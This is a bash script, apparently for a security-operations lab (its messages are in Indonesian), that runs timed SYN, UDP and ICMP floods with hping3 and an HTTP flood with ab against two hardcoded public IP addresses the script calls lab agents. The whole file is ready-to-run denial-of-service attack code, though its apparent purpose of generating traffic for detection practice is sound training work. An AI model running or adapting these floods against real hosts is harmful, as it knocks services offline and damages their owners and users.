#!/bin/bash

RAYA_IP="104.208.86.68"    # raya-agent (server)
MAMET_IP="104.214.176.90"  # mamet-agent (network)

echo "===== SOC LAB - Attacker Script ====="
echo "Target 1 (raya-agent): $RAYA_IP"
echo "Target 2 (mamet-agent): $MAMET_IP"
echo ""

# === 1. SYN FLOOD ===
echo "[*] Memulai SYN Flood ke raya-agent (30 detik)..."
sudo timeout 30 hping3 -S --flood -V -p 80 $RAYA_IP &
sleep 32
echo "[+] SYN Flood selesai"

# === 2. UDP FLOOD ===
echo "[*] Memulai UDP Flood ke mamet-agent (30 detik)..."
sudo timeout 30 hping3 --udp --flood -V -p 53 $MAMET_IP &
sleep 32
echo "[+] UDP Flood selesai"

# === 3. ICMP FLOOD ===
echo "[*] Memulai ICMP Flood ke raya-agent (30 detik)..."
sudo timeout 30 hping3 --icmp --flood -V $RAYA_IP &
sleep 32
echo "[+] ICMP Flood selesai"

# === 4. HTTP FLOOD (sesuai laporan) ===
echo "[*] Memulai HTTP Flood ke raya-agent..."
ab -n 10000 -c 100 http://$RAYA_IP/
echo "[+] HTTP Flood selesai"

echo ""
echo "===== Semua serangan selesai ====="
